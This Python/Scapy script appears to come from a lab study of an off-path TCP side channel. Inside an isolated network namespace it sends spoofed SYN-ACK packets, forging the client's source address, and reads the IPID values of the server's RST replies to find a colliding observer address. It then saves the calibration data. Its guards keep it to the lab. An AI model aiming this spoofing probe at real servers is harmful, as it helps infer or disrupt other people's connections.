#!/usr/bin/env python3
"""Fast bounded collision search inside the fixed, isolated ipc-m namespace.

Same probe as find_collision.py: the observer address M is tested against the
client tuple by comparing the IPID delta of server RSTs. The difference is that
the whole candidate pool is assigned in one `ip -batch` call and one sniffer /
L2 socket is reused for the entire scan.
"""
import argparse
import ipaddress
import json
import pathlib
import queue
import subprocess
import time

SERVER = '10.77.0.1'
CLIENT = '10.77.0.2'
SERVER_PORT = 41000
CLIENT_PORT = 41001
OBSERVER_PORT = 41002
START = int(ipaddress.IPv4Address('10.77.16.1'))


def main():
    p = argparse.ArgumentParser(description=__doc__)
    p.add_argument('--limit', type=int, default=256)
    p.add_argument('--q', type=int, default=4, choices=[2, 4, 8])
    p.add_argument('--out', default='calibration.json')
    a = p.parse_args()
    if not 1 <= a.limit <= 8192:
        p.error('limit must be 1..8192')
    current = subprocess.check_output(['ip', 'netns', 'identify'], universal_newlines=True).strip()
    if current != 'ipc-m':
        p.error('Run through sudo ip netns exec ipc-m, using the isolated lab_topology.sh')
    if subprocess.check_output(['ip', 'route', 'show', 'default'], universal_newlines=True).strip():
        p.error('Observer namespace unexpectedly has a default route')

    candidates = [str(ipaddress.IPv4Address(START + i)) for i in range(a.limit)]
    batch = pathlib.Path('/tmp/ipid_candidates.batch')
    batch.write_text(''.join('addr add %s/16 dev eth0\n' % c for c in candidates))
    subprocess.check_call(['ip', '-batch', str(batch)])

    from scapy.all import AsyncSniffer, Ether, IP, TCP, conf, get_if_hwaddr, getmacbyip
    conf.iface = 'eth0'
    mac = getmacbyip(SERVER)
    if not mac:
        raise SystemExit('Server MAC unavailable; verify the isolated lab topology')
    ether = Ether(src=get_if_hwaddr('eth0'), dst=mac)
    replies = queue.Queue()
    state = {'ready': False}

    def receive(packet):
        if packet.haslayer(IP) and packet.haslayer(TCP) and int(packet[TCP].flags) & 4:
            replies.put((packet[IP].dst, int(packet[IP].id)))

    def started():
        state['ready'] = True

    sniffer = AsyncSniffer(iface='eth0', store=False,
        filter='ip and src host %s and tcp and src port %d and dst port %d' %
               (SERVER, SERVER_PORT, OBSERVER_PORT),
        prn=receive, started_callback=started)
    sniffer.start()
    deadline = time.time() + 3
    while not state['ready'] and time.time() < deadline:
        time.sleep(0.01)
    if not state['ready']:
        sniffer.stop()
        raise SystemExit('Capture could not start; check Scapy/libpcap privileges')
    sock = conf.L2socket(iface='eth0')

    def query(observer):
        while True:
            try:
                replies.get_nowait()
            except queue.Empty:
                break
        sock.send(ether / IP(src=observer, dst=SERVER) /
                  TCP(sport=OBSERVER_PORT, dport=SERVER_PORT, flags='SA', seq=12345, ack=1))
        end = time.time() + 0.7
        while time.time() < end:
            try:
                dst, ipid = replies.get(timeout=max(0.001, end - time.time()))
            except queue.Empty:
                break
            if dst == observer:
                return ipid
        return None

    def measure(observer, q):
        before = query(observer)
        if before is None:
            return {'before': None, 'after': None, 'delta': None}
        for _ in range(q):
            sock.send(ether / IP(src=CLIENT, dst=SERVER) /
                      TCP(sport=CLIENT_PORT, dport=SERVER_PORT, flags='SA', seq=12345, ack=1))
        after = query(observer)
        return {'before': before, 'after': after,
                'delta': (after - before) % 65536 if after is not None else None}

    def calibrate(observer, rounds=10):
        baseline, burst = [], []
        for _ in range(rounds):
            baseline.append(measure(observer, 0))
            burst.append(measure(observer, a.q))
            time.sleep(0.05)
        base_ok = sum(x['delta'] == 1 for x in baseline)
        burst_ok = sum(x['delta'] == a.q + 1 for x in burst)
        all_ids = [x[k] for x in baseline + burst for k in ('before', 'after') if x[k] is not None]
        valid = base_ok >= .8 * rounds and burst_ok >= .8 * rounds and any(all_ids)
        return {'valid': valid, 'baseline_hits': base_ok, 'burst_hits': burst_ok, 'rounds': rounds,
                'baseline': baseline, 'burst': burst, 'created_epoch': time.time()}

    chosen = None
    try:
        for index, candidate in enumerate(candidates):
            base = bursts = None
            for _attempt in range(2):
                base = measure(candidate, 0)
                bursts = [measure(candidate, a.q), measure(candidate, a.q)]
                if base['delta'] is not None and all(x['delta'] is not None for x in bursts):
                    break
            if base['delta'] == 1 and all(x['delta'] == a.q + 1 for x in bursts):
                evidence = calibrate(candidate)
                if evidence['valid']:
                    evidence['config'] = {'lab_cidr': '10.77.0.0/16', 'server': SERVER,
                                          'client': CLIENT, 'observer': candidate, 'q': a.q}
                    path = pathlib.Path(a.out)
                    path.parent.mkdir(parents=True, exist_ok=True)
                    path.write_text(json.dumps(evidence, indent=2))
                    chosen = candidate
                    print(json.dumps({'observer': candidate, 'calibration': str(path),
                                      'checked': index + 1}), flush=True)
                    return
            if index % 32 == 0:
                print('checked=%d; candidate=%s' % (index + 1, candidate), flush=True)
        raise SystemExit('No calibrated collision found in the bounded pool. This is NOT evidence '
                         'that a connection is absent. Check RST IPID, patch status, noise and pool size.')
    finally:
        try:
            sock.close()
        except Exception:
            pass
        try:
            sniffer.stop()
        except Exception:
            pass
        cleanup = [c for c in candidates if c != chosen]
        if cleanup:
            batch.write_text(''.join('addr del %s/16 dev eth0\n' % c for c in cleanup))
            subprocess.call(['ip', '-batch', str(batch)])


if __name__ == '__main__':
    main()
